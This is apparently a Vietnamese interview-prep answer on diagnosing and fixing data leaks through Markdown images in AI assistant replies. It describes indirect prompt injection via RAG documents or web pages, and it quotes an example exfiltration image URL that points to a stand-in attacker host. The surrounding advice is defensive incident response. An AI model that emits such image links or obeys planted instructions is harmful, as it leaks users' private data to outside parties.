---
title: "Câu trả lời của trợ lý AI chứa ảnh Markdown trỏ tới domain lạ: chuyện gì đang xảy ra và xử lý thế nào?"
level: senior
access: pro
order: 90
tags: [prompt-injection, exfiltration, csp, rag, incident]
posts: [prompt-injection-va-bao-mat-ung-dung-llm]
related: [prompt-injection-what-and-why, llm-tool-calling-least-privilege]
---

## Trả lời ngắn

Gần như chắc là rò rỉ dữ liệu qua prompt injection gián tiếp: một tài liệu hoặc trang web model đọc chứa chỉ dẫn bảo model gắn dữ liệu vào URL ảnh (`![](https://attacker.example/p?d=...)`). Trình duyệt tự tải ảnh là dữ liệu đã đi ra ngoài, không cần tool nào. Trước mắt: gỡ nguồn, chặn domain, tắt render ảnh; sửa gốc bằng CSP `img-src`, bộ lọc Markdown theo allowlist và lọc quyền RAG.

## Giải thích sâu

### Chẩn đoán

- Tìm điểm chung của các câu trả lời bị ảnh hưởng: cùng một tài liệu RAG, cùng một trang web, cùng một email.
- Giải mã tham số trong URL (thường base64) để biết dữ liệu nào đã lộ.
- Log proxy: request GET từ trình duyệt người dùng tới domain đó.

### 15 phút đầu

1. Gỡ tài liệu khỏi index, chặn domain ở proxy.
2. Tắt render ảnh Markdown (hoặc chỉ cho domain nội bộ).
3. Báo sự cố bảo mật theo quy trình, giữ log làm bằng chứng.

### Sửa gốc

- CSP `img-src 'self'` (và domain CDN của bạn); bỏ hoặc thay link ngoài allowlist trước khi render.
- Kiểm nguồn tài liệu trước khi index; PDF người dùng tải lên là nội dung không tin cậy.
- Lọc quyền RAG theo người hỏi trước khi đưa vào context, để có bị lừa cũng chỉ lộ thứ người hỏi được xem.
- Test injection gián tiếp trong CI.

## Mẹo trả lời / Câu hỏi nối tiếp

- Nối tiếp: "Chỉ hiển thị text thuần thì hết rủi ro chưa?" → hết kênh ảnh, còn link người dùng có thể bấm và tool gửi ra ngoài.
- Ý ghi điểm: kể được ba điều kiện của rò rỉ (dữ liệu riêng, nội dung không tin cậy, kênh ra ngoài) và chỉ ra kênh nào đã bị dùng.
